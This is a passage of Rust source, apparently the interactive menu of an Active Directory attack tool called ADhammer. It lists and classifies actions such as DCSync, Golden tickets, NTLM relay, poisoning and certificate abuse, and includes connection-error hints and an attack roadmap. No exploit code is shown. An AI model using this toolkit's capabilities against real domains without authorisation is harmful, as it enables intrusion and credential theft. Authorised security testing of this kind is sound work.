                crate::ui::field_err("fix", fix);
            } else if let Some(diag) = diagnose_connection_error(&reason) {
                crate::ui::field_err("cause", diag);
            }
            if let Some(next) = action_failure_hint(action) {
                crate::ui::field_err("next", next);
            }
            checklist.render(&card_title_failed);
            pause_after_action()?;
            Err(e)
        }
    }
}

fn show_action_brief(action: &Action, s: &Session) {
    crate::ui::header_err("Preflight");
    crate::ui::field_story_err("action", action_name(action), crate::ui::Pace::Fast);
    crate::ui::field_story_err(
        &crate::ui::sticker("MODE", crate::ui::Tone::Accent),
        action_mode(action),
        crate::ui::Pace::Fast,
    );
    crate::ui::field_story_err("host", &s.dc, crate::ui::Pace::Fast);
    crate::ui::field_story_err("user", &s.username, crate::ui::Pace::Fast);
    crate::ui::field_story_err(
        &crate::ui::sticker("PROOF", crate::ui::Tone::Good),
        action_proof_hint(action),
        crate::ui::Pace::Normal,
    );
    crate::ui::field_story_err(
        &crate::ui::sticker("WRITES", crate::ui::Tone::Warn),
        action_write_hint(action),
        crate::ui::Pace::Normal,
    );
    if let Some(note) = action_note(action) {
        crate::ui::field_story_err(
            &crate::ui::sticker("NOTE", crate::ui::Tone::Dim),
            note,
            crate::ui::Pace::Important,
        );
    }
}

fn action_name(action: &Action) -> &'static str {
    match action {
        Action::Scan => "Scan",
        Action::Guided => "Auto / Guided",
        Action::Roast => "Roast",
        Action::Spray => "Spray",
        Action::EnumSamr => "Enum SAMR",
        Action::EnumLsa => "Enum LSA",
        Action::NetSweep => "Net sweep",
        Action::DnsEnum => "DNS enumeration",
        Action::AdcsEnum => "AD CS enumeration",
        Action::EnumEsc => "ESC registry enumeration",
        Action::EnumPosture => "Posture enumeration",
        Action::Abuse => "LDAP abuse",
        Action::Coerce => "Coerce",
        Action::Zerologon => "Zerologon detection",
        Action::Rbcd => "RBCD",
        Action::Dcsync => "DCSync",
        Action::Capture => "NTLM capture",
        Action::Poison => "LLMNR / NBT-NS poison",
        Action::Relay => "NTLM relay",
        Action::Exec => "Exec",
        Action::Wmiexec => "WMIexec",
        Action::Winrm => "WinRM",
        Action::Secretsdump => "Secretsdump",
        Action::Gmsa => "gMSA",
        Action::Laps => "LAPS",
        Action::Esc1 => "ESC1",
        Action::Asktgt => "AskTGT",
        Action::Golden => "Golden ticket",
        Action::Silver => "Silver ticket",
        Action::Pth => "Pass-the-ticket",
        Action::EnumSessions => "Session enumeration",
        Action::Unconstrained => "Unconstrained delegation",
        Action::Shadowcred => "Shadow credentials",
        Action::Esc4 => "ESC4",
        Action::Esc17 => "ESC17",
        Action::Forge => "Forge (ESC12)",
        Action::Badsuccessor => "BadSuccessor",
        Action::Dcshadow => "DCShadow detector",
        Action::Constrained => "Constrained delegation",
        Action::Mssql => "MSSQL",
        Action::AttackDns => "ADIDNS write",
        Action::EnumSccm => "SCCM enumeration",
        Action::EnumScom => "SCOM enumeration",
        Action::KerbPkinit => "Kerb PKINIT (pass-the-cert)",
        Action::KerbU2uNt => "Kerb U2U-NT (NT hash extract)",
        Action::GppDecrypt => "GPP decrypt",
        Action::ShowRoadmap => "Roadmap",
        Action::WipeSession => "Wipe session",
        Action::Exit => "Exit",
    }
}

fn action_mode(action: &Action) -> &'static str {
    match action {
        Action::Scan
        | Action::Guided
        | Action::EnumSamr
        | Action::EnumLsa
        | Action::NetSweep
        | Action::DnsEnum
        | Action::AdcsEnum
        | Action::EnumEsc
        | Action::EnumPosture
        | Action::EnumSessions
        | Action::EnumSccm
        | Action::EnumScom
        | Action::Unconstrained
        | Action::Dcshadow
        | Action::Zerologon => "passive / low-impact",
        Action::Roast
        | Action::Spray
        | Action::Gmsa
        | Action::Laps
        | Action::Asktgt
        | Action::KerbPkinit
        | Action::KerbU2uNt
        | Action::Forge
        | Action::GppDecrypt => "credential / validation",
        Action::Capture
        | Action::Poison
        | Action::Relay
        | Action::Exec
        | Action::Wmiexec
        | Action::Winrm
        | Action::Secretsdump
        | Action::Rbcd
        | Action::Constrained
        | Action::Esc1
        | Action::Esc4
        | Action::Esc17
        | Action::Golden
        | Action::Silver
        | Action::Pth
        | Action::Mssql
        | Action::Abuse
        | Action::Coerce
        | Action::Dcsync
        | Action::Shadowcred
        | Action::Badsuccessor
        | Action::AttackDns => "active / impacting",
        Action::ShowRoadmap | Action::WipeSession | Action::Exit => "session",
    }
}

fn action_proof_hint(action: &Action) -> &'static str {
    match action {
        Action::Guided => "multi-step findings, proof snippets, optional export bundle",
        Action::Scan => "findings and control paths",
        Action::Roast => "Kerberos hash material",
        Action::Spray => "valid / invalid login outcomes",
        Action::Gmsa => "managed password hash",
        Action::Laps => "local admin password",
        Action::Asktgt | Action::Golden | Action::Silver | Action::Pth => "ticket / ccache output",
        Action::Exec | Action::Wmiexec | Action::Winrm | Action::Mssql => "command output",
        Action::Relay
        | Action::Esc1
        | Action::Esc4
        | Action::Esc17
        | Action::Forge
        | Action::Shadowcred => "LDAP or certificate proof",
        Action::Dcsync | Action::Secretsdump => "replicated or dumped secret material",
        _ => "stdout / stderr proof in the run output",
    }
}

fn action_write_hint(action: &Action) -> &'static str {
    match action {
        Action::Guided => "writes reports if you export them",
        Action::Asktgt
        | Action::Golden
        | Action::Silver
        | Action::Esc1
        | Action::Esc17
        | Action::Forge => "may write ccache or certificate artifacts",
        Action::Capture
        | Action::Poison
        | Action::Relay
        | Action::Exec
        | Action::Wmiexec
        | Action::Winrm
        | Action::Mssql
        | Action::Abuse
        | Action::Coerce
        | Action::Rbcd
        | Action::Constrained
        | Action::Dcsync
        | Action::Secretsdump
        | Action::Shadowcred
        | Action::Esc4
        | Action::Badsuccessor => "network-side effects likely",
        _ => "no local artifacts unless the action says otherwise",
    }
}

fn action_note(action: &Action) -> Option<&'static str> {
    match action {
        Action::Guided => {
            Some("After the scan, ADhammer will ask what to validate and whether to export proof.")
        }
        Action::Constrained => {
            Some("Uses the same S4U chain as RBCD, but framed for AllowedToDelegateTo abuse.")
        }
        Action::Zerologon => {
            Some("Interactive mode only exposes the safe detector, not the destructive reset path.")
        }
        _ => None,
    }
}

fn action_next_hint(action: &Action) -> Option<&'static str> {
    match action {
        Action::Guided => Some("Open the exported summary or HTML if you chose export; otherwise review the validated findings above."),
        Action::Scan => Some("If findings were interesting, rerun Auto / Guided to validate the strongest paths."),
        _ => Some("Proof is in the command output above. Guided mode is the best path when you need packaged artifacts."),
    }
}

/// Map a raw connection-failure string to a concrete "what actually went wrong" line, so the
/// generic `next:` hint doesn't hide the actual cause. Runs against the already-formatted
/// `anyhow` chain, so it catches both the ldap3/rustls surface text and the inner io::Error kind.
pub(crate) fn diagnose_connection_error(reason: &str) -> Option<&'static str> {
    let r = reason.to_ascii_lowercase();
    // The classic Kali-vs-lab-DC case: LDAPS handshake fails cert verification, DC resets.
    // "Connection reset by peer" over an ldaps:// URL is almost always this.
    if (r.contains("connection reset") || r.contains("os error 104"))
        && (r.contains("ldaps") || r.contains("tls") || r.contains("certificate"))
    {
        return Some(
            "TLS/cert verification likely failed — rerun and answer YES to \"Skip LDAPS certificate verification (lab DC)?\", or pass --insecure, or use ldap:// on 389",
        );
    }
    // Bare "connection reset" without a TLS marker: still most often a channel-binding / signing
    // mismatch on LDAPS, or the DC refused the SASL/bind mid-negotiation.
    if r.contains("connection reset") || r.contains("os error 104") {
        return Some(
            "DC reset the connection mid-bind — usually LDAP-signing/channel-binding enforcement or an untrusted TLS cert; try plain ldap://<host> or add --insecure",
        );
    }
    // Cert-name / chain issues surface differently depending on the TLS backend.
    if r.contains("certificate")
        || r.contains("unknown ca")
        || r.contains("self-signed")
        || r.contains("certificateunknown")
        || r.contains("bad certificate")
    {
        return Some(
            "LDAPS certificate not trusted by this host — answer YES to skip cert verification on a lab DC, or install the DC's CA chain",
        );
    }
    if r.contains("kerberos") || r.contains("krb") || r.contains("gssapi") || r.contains("preauth")
    {
        return Some(
            "Kerberos negotiation failed — check clock skew (<5 min), realm case (UPPERCASE), and SPN/DNS resolution for the DC",
        );
    }
    if r.contains("invalidcredentials") || r.contains("52e") || r.contains("logon failure") {
        return Some(
            "Bind rejected — bad username/password/domain (LDAP result 49 / SEC_E_LOGON_DENIED 0x8009030c)",
        );
    }
    if r.contains("connection refused") || r.contains("os error 111") {
        return Some(
            "Port closed / service not listening — nmap the DC to confirm 389/636/445 are actually open",
        );
    }
    if r.contains("timed out") || r.contains("timeout") {
        return Some(
            "Timeout — firewall dropping packets, or the DC is behind a slow path; retry with --insecure and plain ldap:// to isolate",
        );
    }
    // Bind mid-negotiation drop (EOF/broken pipe): the DC read our BIND then closed
    // rather than replying — typically an unsupported SASL mechanism or a hardened LDAPS
    // that refused the auth level (signing/CBT) without an explicit LDAP-level fault code.
    if r.contains("broken pipe")
        || r.contains("unexpected eof")
        || r.contains("os error 32")
        || r.contains("os error 10054")
    {
        return Some(
            "Server closed the connection mid-handshake — usually unsupported SASL mechanism or LDAP-signing/CBT rejection. Try `--gssapi` for Kerberos signing, or plain `ldap://` on 389 to isolate whether the TLS layer is the problem.",
        );
    }
    // DNS resolution failure — often "no such host" / getaddrinfo errors surfaced by tokio.
    if r.contains("no such host")
        || r.contains("failed to lookup address")
        || r.contains("nodename nor servname")
        || r.contains("os error 11001")
    {
        return Some(
            "Hostname didn't resolve — check your DNS points at the DC (or add it to /etc/hosts). Try `dig +short <host>` / `nslookup <host>`.",
        );
    }
    // Fallback: raw I/O errors that didn't match a more specific branch.
    if r.contains("i/o error") || r.contains("io error") {
        return Some(
            "Low-level I/O error at the socket layer — verify TCP reachability first (`nc -vz <host> <port>`), then retry with `--insecure` if the port is open but TLS is refusing.",
        );
    }
    None
}

fn action_failure_hint(action: &Action) -> Option<&'static str> {
    match action {
        Action::Guided | Action::Scan => Some("Re-check bind identity, DC reachability, and LDAPS settings."),
        Action::Exec | Action::Wmiexec | Action::Winrm | Action::Mssql => {
            Some("Re-check host reachability, service availability, and the privileges of the current identity.")
        }
        _ => Some("Re-check credentials, target context, and any required delegation or CA prerequisites."),
    }
}

fn pause_after_action() -> Result<()> {
    crate::ui::note("Press Enter to return to the menu.");
    let _: String = Input::new()
        .with_prompt("")
        .allow_empty(true)
        .interact_text()?;
    Ok(())
}

fn prompt_confirm(prompt: &str, default: bool) -> Result<bool> {
    crate::ui::note("Controls: Enter=default  y=yes  n=no  Ctrl+C=cancel");
    Confirm::new()
        .with_prompt(prompt)
        .default(default)
        .interact()
        .map_err(Into::into)
}

fn prompt_password(prompt: &str) -> Result<String> {
    match Password::new().with_prompt(prompt).interact() {
        Ok(value) => Ok(value),
        Err(err) => {
            crate::ui::warn(&format!(
                "hidden password input unavailable ({err}) — falling back to visible entry"
            ));
            Input::<String>::new()
                .with_prompt(format!("{prompt} (visible)"))
                .interact_text()
                .map_err(Into::into)
        }
    }
}

fn parse_menu_choice(raw: &str, len: usize) -> Option<usize> {
    let n = raw.parse::<usize>().ok()?;
    if (1..=len).contains(&n) {
        Some(n - 1)
    } else {
        None
    }
}

fn prompt_sid() -> Result<String> {
    Ok(Input::<String>::new()
        .with_prompt("Domain SID (S-1-5-21-a-b-c)")
        .interact_text()?
        .trim()
        .to_string())
}

/// Impersonation identity: user + RID (defaults to Administrator / 500).
fn prompt_impersonation() -> Result<(String, u32)> {
    let user: String = Input::new()
        .with_prompt("Impersonate user")
        .default("Administrator".to_string())
        .interact_text()?;
    let rid: u32 = Input::new()
        .with_prompt("RID")
        .default(500u32)
        .interact_text()?;
    Ok((user, rid))
}

fn print_roadmap_summary() {
    ui::header_err("Open vectors (summary)");
    ui::field_err(
        "Audit ",
        "badSuccessor OU-ACL depth, ESC15/EKUwu, ESC5/6/7/10",
    );
    ui::field_err(
        "Attack",
        "pass-the-ticket, pass-the-hash, constrained delegation",
    );
    ui::field_err("      ", "GMSA/LAPS read, cert enrollment (ESC1/3 exploit)");
    ui::field_err("      ", "ESC8/11 relay, SVCCTL/TSCH remote exec");
    ui::field_err(
        "      ",
        "full-domain DCSync, orchestrated coerce→relay→pkinit",
    );
    ui::field_err("Stack ", "LDAP channel binding, GSSAPI bind (feature flag)");
    ui::field_err("      ", "SVCCTL · TSCH · RRPM · NETLOGON · WINRM clients");
    ui::note("");
    ui::note("  Full matrix: VECTORS.md in the repo root (or next to the binary source).");
    ui::note(
        "  Suggested close order: PTT → ESC5/7 passive → constrained del → GMSA/LAPS → SVCCTL/TSCH → cert enroll",
    );
}

#[cfg(test)]
mod tests {
    use super::parse_menu_choice;

    #[test]
    fn parse_menu_choice_accepts_valid_numbers() {
        assert_eq!(parse_menu_choice("1", 3), Some(0));
        assert_eq!(parse_menu_choice("3", 3), Some(2));
    }

    #[test]
    fn parse_menu_choice_rejects_invalid_numbers() {
        assert_eq!(parse_menu_choice("0", 3), None);
        assert_eq!(parse_menu_choice("4", 3), None);
        assert_eq!(parse_menu_choice("abc", 3), None);
    }

    /// Regression (1.6.2): the wizard migration from `with_initial_text` to
    /// `default` must NOT leave a non-empty `.default(...)` on prompts that
    /// advertise "blank/empty = skip". dialoguer returns the default on a blank
    /// Enter, so a swallowing default defeats skip — the operator who presses
    /// Enter to skip would silently run AXFR / a KDC check / a command instead.
    /// Each skip prompt's builder must set `allow_empty(true)` and no `.default(`.
    #[test]
    fn skippable_prompts_do_not_adopt_a_default_on_blank() {
        let src = include_str!("interactive.rs");
        for marker in [
            "DNS zone for AXFR (blank to skip",
            "Verify against SPN (empty = skip KDC check",
            "Command to run (empty = just prove access",
        ] {
            let at = src
                .find(marker)
                .unwrap_or_else(|| panic!("skip prompt not found: {marker}"));
            let rest = &src[at..];
            let end = rest
                .find(".interact_text(")
                .unwrap_or_else(|| panic!("no .interact_text() after: {marker}"));
            let chain = &rest[..end];
            assert!(
                chain.contains(".allow_empty(true)"),
                "skip prompt must accept empty input: {marker}"
            );
            assert!(
                !chain.contains(".default("),
                "skip prompt must not set a default (blank Enter would adopt it): {marker}"
            );
        }
    }
}
